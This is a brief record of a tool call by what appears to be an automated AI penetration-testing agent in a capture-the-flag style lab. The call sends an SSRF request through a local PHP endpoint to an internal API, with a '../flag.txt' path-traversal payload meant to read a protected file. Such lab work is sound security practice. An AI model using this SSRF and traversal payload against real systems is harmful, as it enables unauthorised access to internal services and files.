# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察内部API对路径遍历payload的响应差异","directly_call_identifier":"ssrf_validation_path_traversal_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/sku_validation?sku=../flag.txt","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"identifier":"ssrf_path_traversal","next_movements":[{"id":"ssrf_validation_path_traversal","op":"doing"}]}
```

